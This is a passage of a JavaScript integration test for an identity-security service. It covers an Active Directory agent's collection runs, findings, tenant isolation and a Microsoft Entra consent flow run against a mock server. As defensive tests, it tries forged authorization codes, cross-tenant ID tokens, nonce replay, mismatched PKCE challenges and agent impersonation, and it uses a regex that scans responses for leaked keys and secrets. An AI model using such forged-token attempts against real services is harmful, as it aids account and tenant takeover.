  const domainAdmins = (members) => ({ objectGuid: '00000000-0000-4000-9000-000000000512', sid: 'S-1-5-21-9-9-9-512', name: 'Domain Admins', sensitiveKey: 'DOMAIN_ADMINS', memberGuids: members, foreignMembers: 0 });
  const nested = { objectGuid: '00000000-0000-4000-9000-000000000600', sid: 'S-1-5-21-9-9-9-600', name: 'Equipe IT', sensitiveKey: null, memberGuids: [guid(2)], foreignMembers: 0 };
  const USERS = [adUser(1), adUser(2), adUser(3, { enabled: false }), adUser(4, { lastLogonTimestamp: new Date(Date.now() - 200 * 86_400_000).toISOString() }), adUser(5, { hasSpn: true }), adUser(6, { objectClass: 'gmsa', hasSpn: true }), adUser(7, { passwordNotRequired: true })];
  const GROUPS = [domainAdmins([guid(1), nested.objectGuid, guid(3)]), nested];
  const completion = (over = {}) => ({ domain: { dnsName: 'corp.example', netbiosName: 'CORP', sid: 'S-1-5-21-9-9-9', forestName: 'corp.example' }, totals: { users: USERS.length, groups: GROUPS.length, chunks: 1 }, complete: { users: true, groups: true }, ...over });
  const waitAgentRun = async (connectionId, runId, token = A) => {
    for (let i = 0; i < 60; i += 1) {
      const run = (await q(`/connections/${connectionId}/runs`, token)).body.find((r) => r.id === runId);
      if (run && !['QUEUED', 'RUNNING'].includes(run.status)) return run;
      await sleep(250);
    }
    return null;
  };
  const beforeAny = (await q('/overview', A)).body;
  assert(beforeAny.metrics === null || beforeAny.metrics.posture !== 'NO_MAJOR_RISK_DETECTED', 'before any collection, the posture cannot read as good');

  const started = await agentCall('/runs');
  assert(started.status === 201, 'the agent opens a run');
  const runId = started.body.runId;
  // Another agent of the same connection cannot open a second run alongside. (The same agent re-opening abandons its own open run: FUN-11, checked
  // by docs/security-audit/evidence/verify-run-lifecycle.mjs.)
  const twinKeys = newKeys();
  const twinIssued = (await post(`/connections/${adConn.id}/agents`, A, { name: 'Agent jumeau' })).body;
  // Enrolment allows 5 calls a minute (kept on purpose), and the checks above used them: past it, wait for the next window.
  let twinEnrol = await api('/sentinel/agent/enroll', { method: 'POST', body: JSON.stringify({ enrollmentToken: twinIssued.enrollmentToken, agentVersion: '1.1.0', publicKey: twinKeys.publicKey }) });
  if (twinEnrol.status === 429) {
    console.log('  (enrolment limit reached: waiting for the next minute)');
    await sleep(61_000);
    twinEnrol = await api('/sentinel/agent/enroll', { method: 'POST', body: JSON.stringify({ enrollmentToken: twinIssued.enrollmentToken, agentVersion: '1.1.0', publicKey: twinKeys.publicKey }) });
  }
  const twinAgent = twinEnrol.body;
  const twinOpen = await agentCall('/runs', undefined, { id: twinAgent.agentId, key: twinKeys.privateKey });
  assert(twinOpen.status === 409, `a second concurrent run on the same connection is refused (got ${twinOpen.status}, issued ${twinIssued?.enrollmentToken ? 'yes' : 'no'}, enrolled ${twinAgent?.agentId ? 'yes' : 'no'})`);
  await del(`/agents/${twinAgent.agentId}`, A);
  assert((await agentCall(`/runs/${runId}/chunks`, { seq: 0, users: [{ ...USERS[0], unicodePwd: 'x' }] })).status === 400, 'a field outside the protocol is refused');
  assert((await agentCall(`/runs/${runId}/chunks`, { seq: 0, organizationId: orgB.user.tenantId, users: [] })).status === 400, 'a chunk cannot name an organisation');
  assert((await agentCall(`/runs/${randomUUID()}/chunks`, { seq: 0, users: [] })).status === 404, 'a run of nobody is refused');
  assert((await agentCall(`/runs/${runId}/chunks`, { seq: 0, users: USERS, groups: GROUPS })).status === 200, 'a valid chunk is accepted');
  assert((await agentCall(`/runs/${runId}/chunks`, { seq: 0, users: USERS, groups: GROUPS })).status === 200, 'sending a chunk again is idempotent');
  assert((await agentCall(`/runs/${runId}/complete`, completion())).status === 200, 'the run is closed');
  const adRun = await waitAgentRun(adConn.id, runId);
  assert(adRun?.status === 'SUCCEEDED', `the agent run succeeds (got ${adRun?.status}, ${adRun?.errorCode})`);
  assert(adRun?.coverage?.adUsers?.status === 'COMPLETE' && adRun?.coverage?.adGroups?.status === 'COMPLETE', 'its coverage is complete');

  const adIdentities = (await q('/identities?source=AD&limit=100', A)).body;
  assert(adIdentities.total === USERS.length, `every AD account is inventoried (${adIdentities.total})`);
  const byName = (name) => adIdentities.data.find((i) => i.accountName === name);
  assert(byName('user1').mfaStatus === 'NOT_VERIFIABLE' && byName('user3').mfaStatus === 'NOT_VERIFIABLE', 'the MFA of an AD account is not verifiable, never absent');
  assert(byName('user6').serviceAccount === 'CONFIRMED' && byName('user6').kind === 'SERVICE_ACCOUNT', 'a gMSA is a confirmed service account');
  assert(byName('user5').serviceAccount === 'SUSPECTED', 'an SPN only makes it suspected');
  assert(byName('user2').privileges.some((p) => p.assignment === 'NESTED'), 'membership through a nested group is seen');
  assert((await q('/identities?privileged=true&source=AD', A)).body.total === 3, 'the privileged filter works server-side');
  const adFindings = (await q('/findings?limit=100', A)).body.data.filter((f) => f.connectionId === adConn.id);
  const adHas = (rule, name) => adFindings.some((f) => f.ruleId === rule && (!name || f.identityId === byName(name).id));
  assert(adHas('AD_PRIV_DISABLED', 'user3'), 'a disabled account in a sensitive group is reported');
  assert(adHas('AD_PRIV_NESTED', 'user2'), 'nested privilege is reported');
  assert(adHas('AD_INACTIVE', 'user4'), 'an inactive account is reported, with its threshold');
  assert(adHas('AD_SERVICE_ACCOUNT_REVIEW', 'user5') && !adHas('AD_SERVICE_ACCOUNT_REVIEW', 'user6'), 'only the suspected service account is to review');
  assert(adHas('AD_PASSWORD_NOT_REQUIRED', 'user7'), 'PASSWD_NOTREQD is reported');
  const adControls = await q('/controls', A);
  assert(adControls.body.find((c) => c.ruleId === 'AD_MFA_NOT_VERIFIABLE' && c.scopeKey === adConn.id)?.status === 'NOT_VERIFIABLE', 'the AD MFA control says not verifiable');
  const baselineFinding = adFindings.find((f) => f.ruleId === 'AD_PRIV_DISABLED');

  // A run whose chunks do not add up: what it missed proves nothing.
  const partial = (await agentCall('/runs')).body.runId;
  await agentCall(`/runs/${partial}/chunks`, { seq: 0, users: [USERS[0]], groups: GROUPS });
  await agentCall(`/runs/${partial}/complete`, completion());
  const partialRun = await waitAgentRun(adConn.id, partial);
  assert(partialRun?.status === 'PARTIAL', `claiming complete with missing users ends PARTIAL (got ${partialRun?.status})`);
  assert((await q('/identities?source=AD&limit=100', A)).body.total === USERS.length, 'a partial collection marks nobody as gone');
  assert((await q(`/findings/${baselineFinding.id}`, A)).body.state === 'OPEN', 'a partial collection resolves nothing');
  assert((await q('/controls', A)).body.find((c) => c.ruleId === 'AD_PRIV_NESTED' && c.scopeKey === adConn.id)?.status !== 'PASS', 'a partial collection gives no PASS');

  // FUN-01: a computer and a member the agent could not read, in Domain Admins. Even if the agent claims its groups complete, the API does not.
  const gapGroups = [{ ...GROUPS[0], computerMembers: 1, unresolvedMembers: 1 }, GROUPS[1]];
  const gapRun = (await agentCall('/runs')).body.runId;
  assert((await agentCall(`/runs/${gapRun}/chunks`, { seq: 0, users: USERS, groups: gapGroups })).status === 200, 'agent 1.1.0 member counts are accepted by the protocol');
  await agentCall(`/runs/${gapRun}/complete`, completion());
  const gapDone = await waitAgentRun(adConn.id, gapRun);
  assert(gapDone?.status === 'PARTIAL' && gapDone?.coverage?.adGroups?.status === 'PARTIAL', `an unreadable member makes the groups partial, whatever the agent claims (got ${gapDone?.status}, ${gapDone?.coverage?.adGroups?.status})`);
  const gapFinding = (await q('/findings?ruleId=AD_PRIV_NON_USER_MEMBERS', A)).body.data?.[0];
  assert(gapFinding?.severity === 'HIGH' && gapFinding?.evidence?.computers === 1 && gapFinding?.evidence?.unreadable === 1 && gapFinding?.evidence?.group === 'Domain Admins', 'a computer and an unreadable member of Domain Admins are reported, not dropped');
  assert((await q(`/findings/${baselineFinding.id}`, A)).body.state === 'OPEN', 'and that partial collection resolves nothing');

  // The agent reports a failure.
  const failing = (await agentCall('/runs')).body.runId;
  assert((await agentCall(`/runs/${failing}/fail`, { errorCode: 'AD_UNREACHABLE' })).status === 200, 'the agent reports a failure');
  const failedRun = await waitAgentRun(adConn.id, failing);
  assert(failedRun?.status === 'FAILED' && failedRun?.errorCode === 'AD_UNREACHABLE', 'the run is failed with the reported code');
  assert((await q(`/findings/${baselineFinding.id}`, A)).body.state === 'OPEN', 'a failed collection resolves nothing');
  const afterFail = (await q('/controls', A)).body.filter((c) => c.scopeKey === adConn.id && c.environment === 'AD' && c.ruleId !== 'AD_MFA_NOT_VERIFIABLE');
  assert(afterFail.every((c) => c.status === 'COLLECTION_ERROR'), `after a failed collection every AD control says so (${[...new Set(afterFail.map((c) => c.status))]})`);
  assert((await q('/overview', A)).body.metrics.posture !== 'NO_MAJOR_RISK_DETECTED', 'a failed collection cannot read as a good posture');

  // Fixed: a complete run without the disabled account resolves its finding, and its return is a reappearance.
  const fixedUsers = USERS.filter((u) => u.objectGuid !== guid(3));
  const fixedGroups = [domainAdmins([guid(1), nested.objectGuid]), nested];
  const send = async (users, groups) => {
    const id = (await agentCall('/runs')).body.runId;
    await agentCall(`/runs/${id}/chunks`, { seq: 0, users, groups });
    await agentCall(`/runs/${id}/complete`, completion({ totals: { users: users.length, groups: groups.length, chunks: 1 } }));
    return waitAgentRun(adConn.id, id);
  };
  await send(fixedUsers, fixedGroups);
  const resolved = (await q(`/findings/${baselineFinding.id}`, A)).body;
  assert(resolved.state === 'RESOLVED' && Boolean(resolved.resolvedAt), 'a complete collection resolves what it no longer sees');
  assert(resolved.events.some((e) => e.event === 'RESOLVED'), 'the resolution is in the history');
  const missing = (await q('/identities?source=AD&includeMissing=true&limit=100', A)).body.data.find((i) => i.accountName === 'user3');
  assert(Boolean(missing?.missingSince), 'a vanished account keeps its history');
  await send(USERS, GROUPS);
  const reopened = (await q(`/findings/${baselineFinding.id}`, A)).body;
  assert(reopened.state === 'OPEN' && reopened.reopenCount === 1 && reopened.events.some((e) => e.event === 'REOPENED'), 'its return is a reappearance, not a new risk');
  const newMember = await send([...USERS, adUser(8)], [domainAdmins([guid(1), nested.objectGuid, guid(3), guid(8)]), nested]);
  assert(newMember?.status === 'SUCCEEDED' && (await q('/findings?ruleId=AD_PRIV_NEW_MEMBER&search=Utilisateur%208', A)).body.total === 1, 'a member added after the baseline is flagged as new');
  assert((await q('/findings?ruleId=AD_PRIV_NEW_MEMBER&search=Utilisateur%201', A)).body.total === 0, 'a member present at the baseline is not');
  // FUN-14: Utilisateur 1 leaves Domain Admins directly and comes back through the nested group: same privilege, other path. Not an arrival.
  const reorganised = await send([...USERS, adUser(8)], [domainAdmins([nested.objectGuid, guid(3), guid(8)]), { ...nested, memberGuids: [guid(2), guid(1)] }]);
  assert(reorganised?.status === 'SUCCEEDED', `the reorganised domain is collected (got ${reorganised?.status})`);
  const user1 = (await q('/identities?source=AD&search=Utilisateur%201', A)).body.data.find((i) => i.accountName === 'user1');
  assert(user1?.privileges.some((p) => p.assignment === 'NESTED') && !user1?.privileges.some((p) => p.assignment === 'DIRECT'), 'the privilege now comes through the nested group');
  assert((await q('/findings?ruleId=AD_PRIV_NEW_MEMBER&search=Utilisateur%201', A)).body.total === 0, 'a privilege that only changed path is not flagged as a new member');
  // FUN-15: same DNS name, another domain SID: another forest that happens to share the name. Refused, never mixed in.
  const twin = (await agentCall('/runs')).body.runId;
  await agentCall(`/runs/${twin}/chunks`, { seq: 0, users: USERS, groups: GROUPS });
  await agentCall(`/runs/${twin}/complete`, completion({ domain: { dnsName: 'corp.example', netbiosName: 'CORP', sid: 'S-1-5-21-7-7-7', forestName: 'corp.example' } }));
  const twinRun = await waitAgentRun(adConn.id, twin);
  assert(twinRun?.status === 'FAILED' && twinRun?.errorCode === 'DOMAIN_MISMATCH', `a domain of the same name but another SID is refused (got ${twinRun?.status}, ${twinRun?.errorCode})`);

  const mismatch = (await agentCall('/runs')).body.runId;
  await agentCall(`/runs/${mismatch}/chunks`, { seq: 0, users: USERS, groups: GROUPS });
  await agentCall(`/runs/${mismatch}/complete`, completion({ domain: { dnsName: 'other.example', netbiosName: null, sid: null, forestName: null } }));
  const mismatchRun = await waitAgentRun(adConn.id, mismatch);
  assert(mismatchRun?.status === 'FAILED' && mismatchRun?.errorCode === 'DOMAIN_MISMATCH', 'an agent pointed at another domain cannot mix it in');
  await send([...USERS, adUser(8)], [domainAdmins([guid(1), nested.objectGuid, guid(3), guid(8)]), nested]);

  // Recommendations: declaring is not fixing.
  const recs = (await q('/recommendations', A)).body;
  assert(recs.items.length > 0 && /validé/.test(recs.ordering), 'recommendations come from real findings and the ordering says what it is');
  const rec = recs.items[0];
  assert((await q(`/recommendations/${rec.key}`, reader, { method: 'PATCH', body: JSON.stringify({ status: 'DECLARED_DONE' }) })).status === 403, 'a reader cannot change a recommendation');
  const openBefore = (await q('/findings?limit=100', A)).body.total;
  const declared = await q(`/recommendations/${rec.key}`, A, { method: 'PATCH', body: JSON.stringify({ status: 'DECLARED_DONE', note: 'Traité selon le ticket 12' }) });
  assert(declared.status === 200, 'an owner declares a recommendation as done');
  assert((await q('/findings?limit=100', A)).body.total === openBefore, 'declaring a recommendation done changes no finding');
  const after = (await q('/recommendations', A)).body.items.find((r) => r.key === rec.key);
  assert(after.status === 'DECLARED_DONE' && Boolean(after.statusBy), 'the declaration has an author and a date');
  assert((await q(`/recommendations/${rec.key}/history`, A)).body.length === 1, 'and a history');
  assert((await q(`/recommendations/${rec.key}/history`, B)).body.length === 0, 'that another organisation does not see');

  // Isolation.
  const anIdentity = adIdentities.data[0];
  const aFinding = adFindings[0];
  assert((await q(`/identities/${anIdentity.id}`, B)).status === 404, "org B cannot read org A's identity");
  assert((await q(`/findings/${aFinding.id}`, B)).status === 404, "org B cannot read org A's finding");
  assert((await q(`/connections/${adConn.id}/runs`, B)).body.length === 0, "org B cannot read org A's run history");
  assert((await post(`/connections/${adConn.id}/sync`, B)).status === 404, "org B cannot start a collection on org A's connection");
  assert((await del(`/connections/${adConn.id}`, B)).status === 404, "org B cannot revoke org A's connection");
  assert((await del(`/connections/${adConn.id}/data`, B)).status === 404, "org B cannot erase org A's data");
  assert((await del(`/agents/${agentId}`, B)).status === 404, "org B cannot revoke org A's agent");
  for (const path of ['/identities', '/findings', '/correlations']) assert((await q(path, B)).body.total === 0, `org B sees nothing of org A in ${path}`);
  assert((await q('/findings?connectionId=' + adConn.id, B)).body.total === 0, 'filtering on another organisation\'s connection returns nothing');
  assert((await q('/overview', B)).body.metrics === null, 'org B has no metrics of its own');
  const exportB = await fetch(`${API_URL}/sentinel/findings/export.csv`, { headers: { Authorization: `Bearer ${B}` } });
  assert(!(await exportB.text()).includes('Utilisateur'), "org B's export contains nothing of org A");
  const exportA = await fetch(`${API_URL}/sentinel/findings/export.csv`, { headers: { Authorization: `Bearer ${A}` } });
  assert(exportA.status === 200 && (await exportA.text()).includes('Utilisateur'), 'the export contains the organisation\'s own findings');
  const bConn = (await post('/connections/ad', B, { label: 'Domaine B' })).body;
  const bIssued = (await post(`/connections/${bConn.id}/agents`, B, { name: 'Agent B' })).body;
  const bKeys = newKeys();
  const bAgent = (await api('/sentinel/agent/enroll', { method: 'POST', body: JSON.stringify({ enrollmentToken: bIssued.enrollmentToken, agentVersion: '1.1.0', publicKey: bKeys.publicKey }) })).body;
  assert((await agentCall(`/runs/${runId}/chunks`, { seq: 1, users: [] }, { id: bAgent.agentId, key: bKeys.privateKey })).status === 404, "an agent cannot write into another organisation's run");
  assert((await agentCall('/heartbeat', {}, { id: agentId, key: bKeys.privateKey })).status === 401, "an agent cannot pass itself off as another");
  await del(`/connections/${bConn.id}`, B);

  // No secret ever comes back.
  const listed = await q('/connections', A);
  const text = JSON.stringify(listed.body);
  assert(listed.status === 200 && !/PRIVATE KEY|secret_?encrypted|enrollmentTokenHash|publicKey|"secret"/i.test(text), 'the connections list carries no secret and no key');
  assert(!/PRIVATE KEY|"secret"/.test(JSON.stringify(adRun)), 'neither does a run');

  // Settings (sentinel.admin) and their effect.
  assert((await api('/sentinel/settings', { method: 'PUT', body: JSON.stringify({ inactivityDays: 5, staleAfterHours: 48, retentionDays: 90 }) }, A)).status === 400, 'settings are bounded');
  const inactiveCount = (await q('/findings?ruleId=AD_INACTIVE', A)).body.total;
  await api('/sentinel/settings', { method: 'PUT', body: JSON.stringify({ inactivityDays: 400, staleAfterHours: 72, retentionDays: 365 }) }, A);
  assert((await q('/findings?ruleId=AD_INACTIVE', A)).body.total < inactiveCount, 'raising the inactivity threshold is applied by the backend');
  await api('/sentinel/settings', { method: 'PUT', body: JSON.stringify({ inactivityDays: 90, staleAfterHours: 72, retentionDays: 365 }) }, A);

  const history = await q('/history', A);
  assert(history.status === 200 && history.body.points.length >= 1, 'the evolution of the indicators is available');

  // The Microsoft part, against the local stand-in.
  const mock = process.env.SENTINEL_GRAPH_MOCK_URL;
  let entraId = null;
  if (!mock) {
    console.log('  (Microsoft part skipped: start test/mock-graph-server.mjs and the API with SENTINEL_GRAPH_TEST_HOST, then set SENTINEL_GRAPH_MOCK_URL)');
  } else {
    const tenant = (suffix) => `${randomUUID().slice(0, 32)}${suffix}`;
    const setTenant = (id, body) => fetch(`${mock}/__set/${id}`, { method: 'POST', body: JSON.stringify(body) });
    // Synthetic directory objects of the stand-in (test/mock-graph-server.mjs): a Global Administrator, and a member with no admin role.
    const MOCK_GA = '00000000-0000-4000-a000-000000000001';
    const MOCK_MEMBER = '00000000-0000-4000-a000-000000000005';
    const callbackUrl = (params) => `${API_URL}/sentinel/connections/microsoft/callback?${new URLSearchParams(params)}`;
    // The browser's part, played by the test: the admin consent comes back (step 2), then the administrator's sign-in comes back with a code (step 3).
    // The stand-in reads the "code" as who signed in; a real Microsoft only issues it to someone who really signed in to that tenant.
    const connect = async (id, token) => {
      let started = await post('/connections/microsoft', token, { tenantId: id });
      // The route allows 10 starts a minute (a protection kept on purpose): past that, the test waits for the next window instead of failing.
      if (started.status === 429) {
        await sleep(61_000);
        started = await post('/connections/microsoft', token, { tenantId: id });
      }
      if (started.status !== 201) return { started };
      const state = new URL(started.body.authorizationUrl).searchParams.get('state');
      const consent = (over = {}) => fetch(callbackUrl({ state, tenant: id, admin_consent: 'True', ...over }), { redirect: 'manual' });
      const signIn = (signInUrl, { oid = MOCK_GA, tid, nonce, challenge, code, ...over } = {}) => {
        const url = new URL(signInUrl);
        const claims = { oid, tid, nonce: nonce ?? url.searchParams.get('nonce'), challenge: challenge ?? url.searchParams.get('code_challenge') };
        return fetch(callbackUrl({ state: url.searchParams.get('state'), code: code ?? Buffer.from(JSON.stringify(claims)).toString('base64url'), ...over }), { redirect: 'manual' });
      };
      // The whole parcours as the given person: consent, then sign-in. Returns the final redirect.
      const callback = async (signInAs = {}) => {
        const afterConsent = await consent();
        const location = afterConsent.headers.get('location') ?? '';
        return /\/oauth2\/v2\.0\/authorize/.test(location) ? signIn(location, signInAs) : afterConsent;
      };
      return { started, state, consent, signIn, callback };
    };
    const landingOf = (response) => response.headers.get('location') ?? '';
    const waitRun = async (connectionId, token) => {
      for (let i = 0; i < 200; i += 1) {
        const runs = (await q(`/connections/${connectionId}/runs`, token)).body;
        if (runs[0] && !['QUEUED', 'RUNNING'].includes(runs[0].status)) return runs[0];
        await sleep(150);
      }
      return null;
    };
    const resync = async (connectionId, token = A) => {
      await post(`/connections/${connectionId}/sync`, token);
      return waitRun(connectionId, token);
    };

    assert((await post('/connections/microsoft', A, { tenantId: 'not-a-guid' })).status === 400, 'a malformed tenant id is refused');
    const ok = tenant('0001');
    const flow = await connect(ok, A);
    assert(flow.started.body.authorizationUrl.includes('/adminconsent'), 'the connection goes through the admin consent');
    const denied = await connect(ok, A);
    const refusedConsent = await denied.consent({ admin_consent: 'False', error: 'access_denied' });
    assert(landingOf(refusedConsent).includes('error=CONSENT_DENIED'), 'a refused consent connects nothing');

    // SEC-01: the consent redirect proves nothing (its parameters come from the browser). It only leads to the administrator's sign-in.
    const afterConsent = await flow.consent();
    const signInUrl = landingOf(afterConsent);
    const signInParams = new URL(signInUrl).searchParams;
    assert(signInUrl.startsWith(`https://login.microsoftonline.com/${ok}/oauth2/v2.0/authorize`) && signInParams.get('response_type') === 'code' && signInParams.get('code_challenge_method') === 'S256' && Boolean(signInParams.get('nonce')), 'a granted consent connects nothing yet: it leads to a sign-in to that tenant, with PKCE and a nonce');
    assert(!(await q('/connections', A)).body.connections.some((c) => c.tenantId === ok), 'the forged-able consent redirect alone links no tenant');
    assert(landingOf(await flow.consent()).includes('error=INVALID_STATE'), 'the consent state works only once');
    const proofFails = async (label, signInAs, expected) => {
      const attempt = await connect(ok, A);
      const landing = landingOf(await attempt.callback(signInAs));
      assert(landing.includes(`error=${expected}`), `${label} (got ${landing.replace(/^.*\?/, '')})`);
    };
    await proofFails('an invented authorization code is refused', { code: 'forged-code' }, 'ADMIN_PROOF_FAILED');
    await proofFails('an ID token issued by another tenant (an account of the attacker\'s own tenant) is refused', { tid: tenant('0001') }, 'ADMIN_PROOF_FAILED');
    await proofFails('an ID token from another sign-in (nonce replay) is refused', { nonce: 'another-sign-in' }, 'ADMIN_PROOF_FAILED');
    await proofFails('a code bound to another PKCE challenge is refused', { challenge: 'not-the-challenge' }, 'ADMIN_PROOF_FAILED');
    await proofFails('a member of the tenant who is not an administrator cannot connect it', { oid: MOCK_MEMBER }, 'NOT_TENANT_ADMIN');
    await proofFails('a cancelled sign-in connects nothing', { error: 'access_denied' }, 'ADMIN_SIGN_IN_CANCELLED');
    assert(!(await q('/connections', A)).body.connections.some((c) => c.tenantId === ok), 'and none of those attempts linked the tenant');

    const signedIn = await flow.signIn(signInUrl, { oid: MOCK_GA });
    assert(landingOf(signedIn).includes('connected=1'), 'a Global Administrator of that very tenant, signed in, connects it');
    assert(landingOf(await flow.signIn(signInUrl, { oid: MOCK_GA })).includes('error=INVALID_STATE'), 'the sign-in state works only once');
    const connections = (await q('/connections', A)).body;
    const entra = connections.connections.find((c) => c.tenantId === ok);
    entraId = entra.id;
    assert(entra.missingPermissions.length === 0 && entra.grantedPermissions.includes('Policy.Read.All'), 'the permissions really granted are read from the token');
    assert(connections.requiredPermissions.every((p) => /\.Read/.test(p.permission)), 'only read permissions are required');
    // SEC-08: starting says nothing about other organisations. Only a proven administrator of the tenant learns that it is linked elsewhere.
    const elsewhere = await connect(ok, B);
    assert(elsewhere.started.status === 201, `typing a tenant id tells nothing about who else uses it (got ${elsewhere.started.status})`);
    assert(landingOf(await elsewhere.callback()).includes('error=TENANT_ALREADY_LINKED'), 'the same tenant cannot be connected to another organisation');
    const again = await connect(ok, A);
    assert(again.started.status === 409 && again.started.body?.code === 'ALREADY_CONNECTED', `an organisation is told that it already connected this tenant itself (got ${again.started.status})`);
    const firstRun = await waitRun(entraId, A);
    assert(firstRun?.status === 'SUCCEEDED', `the first collection follows the consent and succeeds, through a 429 and over several pages (got ${firstRun?.status}, ${firstRun?.errorCode})`);
    assert(firstRun?.counts?.users === 11, `every page of users was read (${firstRun?.counts?.users})`);

    const cloud = async (name) => (await q(`/identities?source=ENTRA&search=${encodeURIComponent(name)}`, A)).body.data[0];
    const nora = await cloud('Nora');
    assert(nora.mfaStatus === 'NOT_REGISTERED' && (await cloud('Uma')).mfaStatus === 'UNKNOWN', 'not registered and unknown are distinct');
    assert((await cloud('Omar')).privileges.some((p) => p.assignment === 'ELIGIBLE'), 'an eligible role is distinguished');
    assert((await cloud('Ada')).privileges.some((p) => p.assignment === 'PERMANENT'), 'a permanent role is distinguished');
    assert((await cloud('Gus')).privileges.some((p) => p.via.includes('Support Admins')), 'a role held through a group reaches its members');
    const app = (await q('/identities?kind=SERVICE_PRINCIPAL', A)).body.data[0];
    assert(app?.mfaStatus === 'NOT_VERIFIABLE', 'an application holding a role is listed and never assessed as a person');

    const hasFinding = async (rule, name) => (await q(`/findings?ruleId=${rule}&search=${encodeURIComponent(name)}`, A)).body.total > 0;
    assert(await hasFinding('ENTRA_PRIV_NO_MFA', 'Bruno'), 'a privileged account without MFA is reported');
    const critical = (await q('/findings?ruleId=ENTRA_PRIV_NO_MFA&search=Bruno', A)).body.data[0];
    assert(critical.severity === 'CRITICAL', 'and is critical');
    assert(await hasFinding('ENTRA_MFA_NOT_REGISTERED', 'Nora'), 'an ordinary account without MFA is reported');
    assert(await hasFinding('ENTRA_PRIV_GUEST', 'Gina'), 'a guest with a role is reported');
    assert(await hasFinding('ENTRA_PRIV_DISABLED', 'Dan'), 'a disabled account with a role is reported');
    assert(await hasFinding('ENTRA_INACTIVE', 'Ivy'), 'an inactive account is reported');
    assert(await hasFinding('ENTRA_PRIV_CA_EXCLUDED', 'Eve'), 'a privileged account excluded through a group is reported');
    assert(!(await hasFinding('ENTRA_PRIV_NO_MFA', 'Ada')), 'a registered administrator is not');
    assert((await q(`/findings/${critical.id}`, A)).body.recommendation?.key === 'PROTECT_PRIVILEGED_MFA', 'a finding explains itself and leads to its recommendation');

    const overview = (await q('/overview', A)).body;
    assert(overview.metrics.mfa.unknown >= 1 && overview.metrics.mfa.rateIsPartial === true, 'the MFA rate says it is partial');
    assert(overview.metrics.mfa.rate === Math.round((overview.metrics.mfa.registered / overview.metrics.mfa.evaluable) * 1000) / 10, 'and its denominator is the evaluable population');
    assert(overview.metrics.mfa.localNotVerifiable > 0, 'local accounts are counted as not verifiable');
    assert(overview.metrics.mfa.policy.find((p) => p.connectionId === entraId)?.state === 'ALL_USERS_ALL_APPS', 'the policy posture is stated as configuration');
    assert(overview.metrics.posture === 'ACTION_REQUIRED', 'a critical finding sets the posture');
    assert(Boolean(overview.definitions.mfaCoverage.formula), 'each indicator documents its formula');
    assert((await q('/findings?ruleId=ENTRA_PRIV_NO_MFA', B)).body.total === 0, 'org B sees nothing of the tenant');

    // Hybrid: the cloud account carries the anchor of no collected local account here, so its domain is out of scope or uncorrelated, never merged on a name.
    const corr = (await q('/correlations', A)).body;
    assert(corr.data.every((c) => c.status !== 'CONFIRMED') || corr.data.every((c) => Boolean(c.cloud && c.local)), 'correlations always keep both sides');
    assert((await hasFinding('HYBRID_PRIV_SYNCED', 'Sam')), 'a tier-0 role on a synced account is reported');
    assert((await hasFinding('HYBRID_UNCORRELATED', 'Sam')), 'a synced account with no local counterpart in the collected domain is reported');
    assert((await q(`/identities/${(await cloud('Sam')).id}`, A)).body.correlations.length === 0, 'and nothing was merged on a guess');

    // Truth: consent withdrawn.
    await setTenant(ok, { consentRevoked: true });
    const noConsent = await resync(entraId);
    assert(noConsent?.status === 'FAILED', `a withdrawn consent fails the collection (got ${noConsent?.status})`);
    assert(['CONSENT_REQUIRED', 'PERMISSION_DENIED', 'TENANT_UNAVAILABLE'].includes(noConsent?.errorCode), `with a stable code (${noConsent?.errorCode})`);
    assert((await q(`/findings/${critical.id}`, A)).body.state !== 'RESOLVED', 'a failed collection does not resolve the critical finding');
    const noConsentControls = (await q('/controls', A)).body.filter((c) => c.scopeKey === entraId && c.environment === 'ENTRA');
    assert(noConsentControls.every((c) => c.status !== 'PASS'), `no control passes on a failed collection (${[...new Set(noConsentControls.map((c) => c.status))]})`);
    assert((await q('/overview', A)).body.metrics.mfa.rate === null, 'and the MFA rate is withheld rather than kept');
    const consentCheck = (await post(`/connections/${entraId}/check`, A)).body;
    assert(consentCheck.reachable === false && Boolean(consentCheck.errorCode), 'the connectivity test says so');
    await setTenant(ok, { consentRevoked: false });

    // Truth: partial inventory.
    await setTenant(ok, { usersFailFromPage2: true });
    const partialEntra = await resync(entraId);
    assert(partialEntra?.status === 'PARTIAL', `an inventory failing on page 2 is partial (got ${partialEntra?.status})`);
    assert((await q('/identities?source=ENTRA&search=Ivy', A)).body.total === 1, 'accounts not read this time are not marked as gone');
    assert(await hasFinding('ENTRA_INACTIVE', 'Ivy'), 'and their findings stay');
    assert((await q(`/findings/${critical.id}`, A)).body.state !== 'RESOLVED', 'a partial collection resolves nothing');
    await setTenant(ok, { usersFailFromPage2: false });

    // Real fix, then deletion.
    await resync(entraId);
    assert((await q(`/findings/${critical.id}`, A)).body.state === 'OPEN', 'once collected again, the finding is confirmed open');
    await setTenant(ok, { fixedMfa: true });
    await resync(entraId);
    const fixed = (await q(`/findings/${critical.id}`, A)).body;
    assert(fixed.state === 'RESOLVED', 'a registered method resolves the finding');
    await setTenant(ok, { fixedMfa: false });
    await resync(entraId);
    assert((await q(`/findings/${critical.id}`, A)).body.reopenCount === 1, 'and its loss is a reappearance');
    await setTenant(ok, { removedUser: '00000000-0000-4000-a000-000000000004' });
    await resync(entraId);
    assert((await q('/findings?ruleId=ENTRA_MFA_NOT_REGISTERED&search=Nora', A)).body.total === 0, 'an account deleted in the source, per a complete inventory, resolves its findings');
    assert(Boolean((await q(`/identities/${nora.id}`, A)).body.missingSince), 'and keeps its history');

    // Lasting limits.
    const noLicence = tenant('0002');
    const licenceFlow = await connect(noLicence, B);
    await licenceFlow.callback();
    const bConnection = (await q('/connections', B)).body.connections.find((c) => c.tenantId === noLicence);
    const licenceRun = await waitRun(bConnection.id, B);
    assert(licenceRun?.status === 'PARTIAL', `a tenant without premium licence collects what it can (got ${licenceRun?.status}, ${licenceRun?.errorCode})`);
    assert(licenceRun?.coverage?.users?.status === 'COMPLETE', 'the inventory still goes through');
    assert(licenceRun?.coverage?.signIn?.status === 'LICENSE_REQUIRED' && licenceRun?.coverage?.mfaRegistration?.status === 'LICENSE_REQUIRED' && licenceRun?.coverage?.caPolicies?.status === 'LICENSE_REQUIRED', 'each dataset says the licence is the reason');
    const licenceControls = (await q('/controls', B)).body;
    assert(licenceControls.find((c) => c.ruleId === 'ENTRA_MFA_NOT_REGISTERED').status === 'NOT_VERIFIABLE' && licenceControls.find((c) => c.ruleId === 'ENTRA_CA_NO_MFA_POLICY').status === 'NOT_VERIFIABLE', 'its MFA controls are not verifiable, not passed');
    assert((await q('/overview', B)).body.metrics.mfa.rate === null, 'and it shows no MFA rate');
